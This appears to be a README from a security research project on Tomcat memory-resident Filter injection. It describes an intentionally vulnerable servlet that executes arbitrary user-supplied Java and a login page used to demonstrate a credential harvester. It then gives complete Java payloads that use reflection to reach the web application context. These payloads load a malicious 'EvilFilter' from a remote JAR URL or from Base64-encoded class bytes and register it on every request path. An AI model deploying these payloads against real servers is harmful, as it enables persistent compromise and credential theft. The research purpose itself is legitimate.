# Servlet Vulnerability
This subdirectory holds the source code to the vulnerable web application which allows the user to input arbitrary Java code which gets executed. It can be found under the Java file [Codeservlet](CodeServlet.java).

This Servlet also offers a `Login` button, which asks the user for authentication. There is no correct credential combination, it only serves as a demonstration of the credential harvester, assuming it was installed before.

If the [setup script](/setup.sh) has been used to setup a test environment, this Servlet will be automatically installed onto the Tomcat server, and will be accessible on the URL http://localhost:8080/example.

### Manually compiling the Servlet
If not (or if you wish to modify its behaviour), this  Servlet can be manually compiled using the following command, including the classpath to servlet api dependency and the destination:

 `javac CodeServlet.java -cp "\path\to\tomcat\lib\servlet-api.jar" -d "\path\to\tomcat\webapps\ROOT\WEB-INF\classes\"`
 
  This command automatically places the resulting `.class` file into the directory where Tomcat can read it. Usually, the registration of this Servlet must be finished by modifying the `web.xml` file, but this `CodeServlet` uses the annotation registration, which means it must not be modified (if annotation scanning has been enabled, as seen in the `setup.sh` script). For the changes to take place, Tomcat must be restarted afterwards.

### Testing if it works
To test the functionality of this Servlet, a simple HTTP-listener can be started using `python3 -m http.server 1883`. If the following payload is entered into the field within the vulnerable application, the HTTP-listener should receive a request.

```java
import java.net.*;

try {
    URI uri = new URI("http://localhost:1883/test");
    URL url = uri.toURL();
    HttpURLConnection con = (HttpURLConnection) url.openConnection();
    con.setRequestMethod("GET");
    con.getResponseCode();
}catch (Exception e){
    e.printStackTrace();
}
```

## Filter registering payload
Below is the actual Java payload which is capable of installing a custom Servlet Filter if executed by a Servlet aware server. This is essentially all necessary code of the chapter 3.2: Registering the filter at runtime.

After initiating this payload it is crucial to send a HTTP request to the targeted application, as that will spawn a HTTP-thread for it, which is then used to dynamically register the Filter. If you just wait, another application thread may spawn, which will then receive the Filter instead of the target application.

> **_NOTE:_**  This payload uses the URLClassLoader to load the malicious Filter from the URL http://localhost:1883/EvilFilter.jar. If that JAR containing the Filter is not being served at that location, it will not work. Additionally, it will continue to search for that JAR inside an endless loop on the server (not good).

> **_NOTE:_** Please also try the [approach of including the Base64-encoded .class bytes](#alternative-approach). That approach does not require an outgoing HTTP connection!
   
```java
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.net.URL;
import java.net.URLClassLoader;
import java.util.Set;
import java.util.Base64;

boolean infected = false;
while (!infected) {
    Set<Thread> threads = Thread.getAllStackTraces().keySet();
    for (Thread t : threads) {
        try {
            ClassLoader cl = t.getContextClassLoader();
            Class<?> wCL = Class.forName("org.apache.catalina.loader.WebappClassLoaderBase", false, cl);
            if (wCL.isInstance(cl)){
                // Fetch context
                Field res = wCL.getDeclaredField("resources");
                res.setAccessible(true);
                Object resources = res.get(cl);
                Method getContext = resources.getClass().getDeclaredMethod("getContext");
                Object context = getContext.invoke(resources);
                Class<?> stdctxClass = context.getClass();
                // Load filter via URLClassLoader
                URL filterJar = new URL("http://localhost:1883/EvilFilter.jar");
                URLClassLoader ucl = new URLClassLoader(new URL[]{filterJar}, cl);
                // Create Filter
                Class<?> c = Class.forName("org.example.EvilFilter", true, ucl);
                Object myFilter = c.getDeclaredConstructor().newInstance();
                // 1. Create a FilterDef
                Class<?> fDC = Class.forName("org.apache.tomcat.util.descriptor.web.FilterDef", true, cl);
                Object filterDef = fDC.getDeclaredConstructor().newInstance();
                Method setFilterClass = filterDef.getClass().getMethod("setFilterClass", String.class);
                setFilterClass.invoke(filterDef, "EvilFilter");
                Method setFilterName = filterDef.getClass().getMethod("setFilterName", String.class);
                setFilterName.invoke(filterDef, myFilter.getClass().getName());
                Class<?> fC = Class.forName("jakarta.servlet.Filter", true, cl);
                Method setFilter = filterDef.getClass().getMethod("setFilter", fC);
                setFilter.invoke(filterDef, myFilter);
                // Add FilterDef to Context
                Method addFilterDef = stdctxClass.getMethod("addFilterDef", fDC);
                addFilterDef.invoke(context, filterDef);
                // 2. Create a FilterMap
                Class<?> fMC = Class.forName("org.apache.tomcat.util.descriptor.web.FilterMap", true, cl);
                Object filterMap = fMC.getDeclaredConstructor().newInstance();
                Method setFilterName2 = filterMap.getClass().getMethod("setFilterName", String.class);
                setFilterName2.invoke(filterMap, myFilter.getClass().getName());
                Method setDispatcher2 = filterMap.getClass().getMethod("setDispatcher", String.class);
                setDispatcher2.invoke(filterMap, "REQUEST");
                Method addURLPattern2 = filterMap.getClass().getMethod("addURLPattern", String.class);
                addURLPattern2.invoke(filterMap, "/*");
                // Add FilterMap to Context
                Method addFilterMap = stdctxClass.getMethod("addFilterMap", fMC);
                addFilterMap.invoke(context, filterMap);
                // 3. Start filters
                Method filterStart = stdctxClass.getMethod("filterStart");
                filterStart.invoke(context);
                infected = true;
                break;
            }
        } catch (Exception e) {
        continue;
        }
    }
}
```

### Alternative approach
The alternative approach of loading the custom `EvilFilter` is including the Base64 encoded class file of the custom Filter. The class can be encoded using the bash command `base64 -w 0 /path/to/EvilFilter.class`.

```java
/* Within the payload, replace these steps ...
// Load filter via URLClassLoader
URL filterJar = new URL("http://localhost:1883/EvilFilter.jar");
URLClassLoader ucl = new URLClassLoader(new URL[]{filterJar}, cl);
// Create Filter
Class<?> c = Class.forName("org.example.EvilFilter", true, ucl);
Object myFilter = c.getDeclaredConstructor().newInstance();
*/
// with these ...
                String b64 = "..."; // Place b64 in this string!
                byte[] bytes = Base64.getDecoder().decode(b64);
                Method m = ClassLoader.class.getDeclaredMethod("defineClass", String.class, byte[].class, int.class, int.class);
                m.setAccessible(true);
                m.invoke(cl, "org.example.EvilFilter", bytes, 0, bytes.length);
                // Create Filter (do not use URLClassLoader ucl here!!!)
                Class<?> c = Class.forName("org.example.EvilFilter", true, cl);
                Object myFilter = c.getDeclaredConstructor().newInstance();
```
